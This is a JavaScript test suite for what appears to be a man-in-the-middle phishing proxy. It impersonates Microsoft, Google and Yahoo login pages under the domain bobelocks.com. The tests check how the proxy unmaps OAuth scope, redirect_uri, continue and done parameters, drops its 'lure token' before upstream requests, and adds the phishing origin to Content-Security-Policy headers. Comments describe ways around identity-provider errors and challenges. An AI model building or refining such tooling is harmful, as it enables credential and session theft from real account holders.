'use strict';

// AAD identifier-URI handling: scope/resource/redirect_uri are resolved by exact
// string, not DNS, so the phish host must be unmapped back to the real origin on
// the way upstream (authorize query, token form body) or AAD answers
// AADSTS500011 (resource) / AADSTS50011 (redirect_uri).

const test = require('node:test');
const assert = require('node:assert');

const { buildHostMap, rewriteRequestQuery, rewriteFormBody, rewriteAadScope, rewriteMetaHost, unmapScopeValue, buildTextReplacer } = require('../src/main/proxy/rewrite');
const { addSelfToCsp } = require('../src/main/proxy/server');

function map() {
  const m = buildHostMap([
    { orig: 'outlook.office.com', phish: 'outlook.bobelocks.com' },
    { orig: 'outlook.cloud.microsoft', phish: 'outlook.cloud.bobelocks.com' },
    { orig: 'login.microsoftonline.com', phish: 'login.bobelocks.com' }
  ], 'bobelocks.com');
  m.port = 8443;
  return m;
}

test('unmapScopeValue maps our host back to the real resource and drops our port', () => {
  const out = decodeURIComponent(unmapScopeValue('https%3A%2F%2Foutlook.bobelocks.com%3A8443%2F.default', map()));
  assert.strictEqual(out, 'https://outlook.office.com/.default');
});

test('rewriteRequestQuery unmaps scope/redirect_uri but leaves other params', () => {
  const q = '/common/oauth2/v2.0/authorize?client_id=abc&scope=' +
    encodeURIComponent('https://outlook.bobelocks.com:8443/.default openid') +
    '&redirect_uri=' + encodeURIComponent('https://outlook.cloud.bobelocks.com:8443/mail/') + '&state=xyz';
  const out = rewriteRequestQuery(q, map());
  assert.match(out, /client_id=abc/);
  assert.match(out, /state=xyz/);
  assert.match(decodeURIComponent(out), /scope=https:\/\/outlook\.office\.com\/\.default openid/);
  assert.match(decodeURIComponent(out), /redirect_uri=https:\/\/outlook\.cloud\.microsoft\/mail\//);
});

test('rewriteRequestQuery unmaps continue/followup to the Google origin host (Google 400s otherwise)', () => {
  const g = buildHostMap([
    { orig: 'accounts.google.com', phish: 'accounts.bobelocks.com' },
    { orig: 'myaccount.google.com', phish: 'myaccount.bobelocks.com' }
  ], 'bobelocks.com');
  g.port = 8443;
  const q = '/ServiceLogin?passive=1209600&continue=' +
    encodeURIComponent('https://accounts.bobelocks.com:8443/?l=abc') +
    '&followup=' + encodeURIComponent('https://accounts.bobelocks.com/?l=abc');
  const out = decodeURIComponent(rewriteRequestQuery(q, g));
  assert.match(out, /passive=1209600/);
  assert.match(out, /continue=https:\/\/accounts\.google\.com\/\?l=abc/);
  assert.match(out, /followup=https:\/\/accounts\.google\.com\/\?l=abc/);
  // a non-phish continue is left alone
  assert.match(decodeURIComponent(rewriteRequestQuery('/x?continue=' + encodeURIComponent('https://example.com/a'), g)), /continue=https:\/\/example\.com\/a/);
});

test('rewriteRequestQuery drops our l= lure token upstream', () => {
  // `l` is the proxy's lure token; no IdP knows it. Forwarding it changed how
  // Yahoo's login treated the hop (device challenge instead of verification
  // selector). Other params must survive.
  const q = rewriteRequestQuery('/validate?l=abc&authMechanism=primary&acrumb=xyz', map());
  assert.doesNotMatch(q, /[?&]l=/);
  assert.match(q, /authMechanism=primary/);
  assert.match(q, /acrumb=xyz/);
  assert.strictEqual(rewriteRequestQuery('/validate?l=abc', map()), '/validate');
});

test('rewriteRequestQuery unmaps Yahoo done= back to the real host', () => {
  // Yahoo's login challenge carries `done=<landing>`. Left mapped, upstream sees
  // our apex there and the password/validate step answers session-expired even
  // though the username step passed. Unmap it like Google's continue.
  const y = buildHostMap([
    { orig: 'login.yahoo.com', phish: 'ylogin.bobelocks.com' },
    { orig: 'www.yahoo.com', phish: 'ywww.bobelocks.com' }
  ], 'bobelocks.com');
  const q = '/account/challenge/password/validate?authMechanism=primary&display=login&done=' +
    encodeURIComponent('https://ywww.bobelocks.com/') + '&sessionIndex=QQ--&acrumb=abc';
  const out = decodeURIComponent(rewriteRequestQuery(q, y));
  assert.match(out, /done=https:\/\/www\.yahoo\.com\//);
  assert.match(out, /sessionIndex=QQ--/);
  assert.match(out, /acrumb=abc/);
});

test('rewriteRequestQuery unmaps Yahoo avatar fallback_url', () => {
  const y = buildHostMap([
    { orig: 'data.mail.yahoo.com', phish: 'ymdata.bobelocks.com' },
    { orig: 's.yimg.com', phish: 'img.bobelocks.com' }
  ], 'bobelocks.com');
  const q = '/xobni/v5/endpoints/smtp:a@b.c/photo?fallback_url=' +
    encodeURIComponent('https://img.bobelocks.com/dh/ap/social/profile.png');
  assert.match(decodeURIComponent(rewriteRequestQuery(q, y)), /fallback_url=https:\/\/s\.yimg\.com\//);
});

test('rewriteFormBody unmaps redirect_uri in a token POST body', () => {
  const body = 'grant_type=authorization_code&redirect_uri=' +
    encodeURIComponent('https://outlook.cloud.bobelocks.com:8443/mail/') + '&code=abc';
  const out = rewriteFormBody(body, map());
  assert.match(out, /grant_type=authorization_code/);
  assert.match(out, /code=abc/);
  assert.match(decodeURIComponent(out), /redirect_uri=https:\/\/outlook\.cloud\.microsoft\/mail\//);
});

test('a /.default resource keeps the real host in page text', () => {
  const replace = buildTextReplacer(map());
  assert.match(replace('const s = "https://outlook.office.com/.default";'), /https:\/\/outlook\.office\.com\/\.default/);
  // A normal URL to the same host is still mapped (and gets our port).
  assert.match(replace('https://outlook.office.com/mail/'), /https:\/\/outlook\.bobelocks\.com:8443\/mail\//);
});

test('rewriteAadScope swaps the MSA resource scope for the AAD one (query + body)', () => {
  // encoded form (authorize query / token body)
  const enc = 'client_id=x&scope=' + encodeURIComponent('service::outlook.office.com::MBI_SSL openid profile offline_access') + '&state=s';
  const out = rewriteAadScope(enc);
  assert.strictEqual(decodeURIComponent(out), 'client_id=x&scope=https://outlook.office.com/.default openid profile offline_access&state=s');
  // raw form
  assert.match(decodeURIComponent(rewriteAadScope('scope=service::outlook.office.com::MBI_SSL openid')), /scope=https:\/\/outlook\.office\.com\/\.default openid/);
  // unrelated scope untouched
  assert.strictEqual(rewriteAadScope('scope=openid+profile'), 'scope=openid+profile');
});

test('rewriteMetaHost maps a bare-hostname meta content, leaves other meta values', () => {
  const replaceHosts = (s) => s.split('guce.yahoo.com').join('guce.bobelocks.com');
  assert.strictEqual(rewriteMetaHost('guce.yahoo.com', replaceHosts), 'guce.bobelocks.com');
  assert.strictEqual(rewriteMetaHost('IE=edge', replaceHosts), 'IE=edge');
  assert.strictEqual(rewriteMetaHost('width=device-width', replaceHosts), 'width=device-width');
  assert.strictEqual(rewriteMetaHost('en-US', replaceHosts), 'en-US');
  // values with a scheme/path are handled by the URL rewriter, not here
  assert.strictEqual(rewriteMetaHost('https://guce.yahoo.com/', replaceHosts), 'https://guce.yahoo.com/');
});

test('unmapUrl maps a phish URL back to the real host and drops the proxy port', () => {
  const { unmapUrl, buildHostMap } = require('../src/main/proxy/rewrite');
  const m = buildHostMap([{ orig: 'login.yahoo.com', phish: 'ylogin.bobelocks.com' }, { orig: 'guce.yahoo.com', phish: 'guce.bobelocks.com' }], 'bobelocks.com');
  m.port = 8443;
  assert.strictEqual(unmapUrl('https://ylogin.bobelocks.com:8443', m), 'https://login.yahoo.com');
  assert.strictEqual(unmapUrl('https://guce.bobelocks.com:8443/v1/x?y=1', m), 'https://guce.yahoo.com/v1/x?y=1');
  assert.strictEqual(unmapUrl('https://example.com/a', m), 'https://example.com/a');
});

test('addSelfToCsp adds our origin to source-list directives only', () => {
  const csp = "default-src 'self'; connect-src https://login.microsoftonline.com; report-uri https://x/report";
  const out = addSelfToCsp(csp, 'bobelocks.com', 8443);
  assert.match(out, /connect-src https:\/\/login\.microsoftonline\.com https:\/\/bobelocks\.com:8443 https:\/\/\*\.bobelocks\.com:8443/);
  assert.match(out, /default-src 'self' https:\/\/bobelocks\.com:8443/);
  assert.match(out, /report-uri https:\/\/x\/report(;|$)/);
  // no port on 443
  assert.match(addSelfToCsp('connect-src x', 'a.test', 443), /connect-src x https:\/\/a\.test https:\/\/\*\.a\.test/);
});

test('addSelfToCsp names flat phish hosts even when a deep CSP entry is aligned', () => {
  // `*.analytics.home` is not our flat `upsanalytics.home`: the wildcard after
  // the subdomain never matches, so the entry alone is not enough.
  const phishlet = { hostMap: { entries: [{ orig: 'ups.analytics.yahoo.com', phish: 'upsanalytics.home' }] } };
  const out = addSelfToCsp('img-src *.analytics.home', 'home', 443, phishlet);
  assert.match(out, /img-src \*\.analytics\.home https:\/\/home https:\/\/\*\.home https:\/\/upsanalytics\.home/);
  assert.match(addSelfToCsp('img-src x', 'home', 443, { hostMap: { entries: [] } }), /https:\/\/\*\.home/);
});
